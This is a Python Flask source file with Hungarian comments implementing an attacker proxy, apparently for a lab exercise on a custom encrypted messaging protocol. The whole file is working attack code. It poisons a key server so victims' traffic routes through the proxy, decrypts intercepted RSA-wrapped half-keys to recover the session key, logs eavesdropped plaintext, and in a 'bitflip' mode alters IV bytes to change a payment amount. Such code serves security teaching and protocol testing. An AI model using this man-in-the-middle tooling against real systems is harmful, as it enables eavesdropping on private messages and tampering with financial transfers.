import os
import json
import threading

import requests
from flask import Flask, request, jsonify, Response
from Crypto.PublicKey import RSA

import common


# letrehozza a tamado proxy flask alkalmazast
def create_proxy(cfg):
    app = Flask("proxy")
    log, log_lines = common.make_logger("PROXY")

    st = {
        "public_url": cfg["public_url"],
        "control_token": cfg.get("control_token", ""),
        "rsa": RSA.generate(2048),
        "mode": None,
        "keyserver_url": None,
        "victims": {},
        "orig": None,
        "targ": None,
        "sessions": {},
    }
    log("-", "RSA kulcspar generalva (2048 bit)")

    # letrehoz egy uj session bejegyzest a proxynak
    def new_sess():
        return {"init": None, "algo": None, "kA": None, "kB": None, "key": None, "minit": 0}

    # passziv tamadasnal elkapja a felkulcsokat es visszafejti az uzeneteket
    def passive_touch(env, s):
        mtype = env["type"]
        frm = env["from"]
        sid = env["session_id"]
        if mtype == "halfsecret":
            # visszafejtjuk a felkulcsot a proxy sajat kulcsaval
            half = common.rsa_decrypt(st["rsa"], common.b64d(env["payload"]))
            if frm == s["init"]:
                s["kA"] = half
            else:
                s["kB"] = half
            log(sid, f"elkapott felkulcs {frm}-tol: {half.hex()}")
            # ujratitkositjuk a valodi cimzett nyilvanos kulcsaval
            real_pk = common.pubkey_from_json(st["victims"][env["to"]]["pubkey"])
            env = dict(env)
            env["payload"] = common.b64e(common.rsa_encrypt(real_pk, half))
            # ha mindket felkulcs es az algoritmus is megvan, kiszamoljuk a kozos kulcsot
            if s["kA"] and s["kB"] and s["algo"]:
                try:
                    _, _, keylen = common.algo_funcs(s["algo"])
                    s["key"] = common.common_key(s["kA"], s["kB"], keylen)
                    log(sid, f"KOZOS KULCS megfejtve: {s['key'].hex()}")
                except Exception as e:
                    log(sid, f"ismeretlen algoritmus, a kulcs nem szamolhato ki: {e}")
        elif mtype == "msg" and s.get("key"):
            try:
                text = common.decrypt_msg(env["payload"], s["key"], s["algo"]).decode("utf-8", "replace")
                log(sid, f"LEHALLGATOTT uzenet ({frm}->{env['to']}): {text}")
            except Exception as e:
                log(sid, f"visszafejtes hiba: {e}")
        return env

    # aktiv tamadasnal modositja az utalasuzenet iv bajtjait
    def bitflip_touch(env, s):
        mtype = env["type"]
        frm = env["from"]
        sid = env["session_id"]
        if mtype == "msg" and frm == s["init"]:
            # a kezdemenyezo elso msg uzenete az utalas
            if s["minit"] == 0:
                env = dict(env)
                raw = bytearray(common.b64d(env["payload"]))
                orig = st["orig"]
                targ = st["targ"]
                # az osszeg az osszeg= (7 bajt) utan all, tehat az iv 7..15 bajtjait xoroljuk
                for i in range(len(orig)):
                    raw[7 + i] ^= ord(orig[i]) ^ ord(targ[i])
                env["payload"] = common.b64e(bytes(raw))
                log(sid, f"BITFLIP: osszeg {orig} -> {targ} (IV modositva)")
            s["minit"] += 1
        return env

    # kezeli a bejovo boritekot es tovabbitja a valodi cimzettnek
    def relay(env):
        to = env.get("to")
        frm = env.get("from")
        sid = env.get("session_id")
        mtype = env.get("type")
        log(sid, f"boritek erkezett: {mtype} {frm}->{to}")
        if to not in st["victims"]:
            log(sid, f"ismeretlen cimzett: {to}")
            return
        s = st["sessions"].setdefault(sid, new_sess())
        # a hello kuldoje a kezdemenyezo
        if mtype == "hello":
            s["init"] = frm
        # az ack bol kiolvassuk a valasztott algoritmust
        if mtype == "ack":
            try:
                s["algo"] = json.loads(common.b64d(env["payload"]))["chosen"]
            except Exception:
                pass
        if st["mode"] == "passive":
            env = passive_touch(env, s)
        elif st["mode"] == "bitflip":
            env = bitflip_touch(env, s)
        common.send(st["victims"][to]["url"], env)
        log(sid, f"tovabbitva {mtype}: {frm} -> {to}")

    # ellenorzi a vezerlo tokent a keres fejleceben
    def token_ok():
        return request.headers.get("X-Control-Token", "") == st["control_token"]

    # ellenorzi hogy a boritekban megvan e mind az ot kotelezo mezo
    def valid_envelope(env):
        keys = ("type", "from", "to", "session_id", "payload")
        return isinstance(env, dict) and all(k in env for k in keys)

    # fogadja a boritekot es hatterszalon tovabbitja
    @app.post("/inbox")
    def inbox():
        env = request.get_json(silent=True)
        if not valid_envelope(env):
            return jsonify({"error": "bad request"}), 400
        threading.Thread(target=relay, args=(env,), daemon=True).start()
        return jsonify({"status": "accepted"}), 202

    # beallitja a tamadast es felulirja az aldozatok bejegyzeseit a keyserveren
    @app.post("/control/attack")
    def control_attack():
        if not token_ok():
            return jsonify({"error": "unauthorized"}), 401
        body = request.get_json(silent=True)
        if not isinstance(body, dict) or "keyserver" not in body or "victims" not in body or "mode" not in body:
            return jsonify({"error": "bad request"}), 400
        ks = body["keyserver"]
        victims = body["victims"]
        mode = body["mode"]
        orig = body.get("original_amount")
        targ = body.get("target_amount")
        if mode == "bitflip" and (not orig or not targ or len(orig) != len(targ)):
            return jsonify({"error": "bad request"}), 400

        # eloszor lekerjuk az aldozatok valodi adatait a feluliras elott
        new_victims = {}
        for v in victims:
            r = requests.get(ks.rstrip("/") + "/lookup/" + v, timeout=30)
            if r.status_code != 200:
                log("-", f"aldozat lekerdezese sikertelen: {v} (HTTP {r.status_code})")
                return jsonify({"error": "victim not found"}), 400
            d = r.json()
            new_victims[v] = {"url": d["url"], "pubkey": d["pubkey"]}
            log("-", f"aldozat valodi adatai elmentve: {v} -> {d['url']}")

        # elmentjuk az uj allapotot
        st["mode"] = mode
        st["keyserver_url"] = ks
        st["orig"] = orig
        st["targ"] = targ
        st["victims"] = new_victims
        st["sessions"] = {}

        # felulirjuk mindket aldozatot a keyserveren
        for v in victims:
            if mode == "passive":
                pubkey = common.pubkey_to_json(st["rsa"].publickey())
            else:
                pubkey = new_victims[v]["pubkey"]
            rr = requests.post(
                ks.rstrip("/") + "/register",
                json={"client_id": v, "url": st["public_url"], "pubkey": pubkey},
                timeout=30,
            )
            log("-", f"beregisztralva {v} ala a proxy cime (HTTP {rr.status_code})")

        log("-", f"tamadas beallitva: mod={mode} aldozatok={victims}")
        return jsonify({"status": "ok"}), 200

    # visszaadja a naplot ha jo a token
    @app.get("/log")
    def getlog():
        if not token_ok():
            return jsonify({"error": "unauthorized"}), 401
        return Response("\n".join(log_lines), mimetype="text/plain")

    return app


if __name__ == "__main__":
    cfg = {
        "public_url": os.environ.get("PUBLIC_URL", "http://localhost:5003"),
        "control_token": os.environ.get("CONTROL_TOKEN", ""),
    }
    app = create_proxy(cfg)
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5003)))
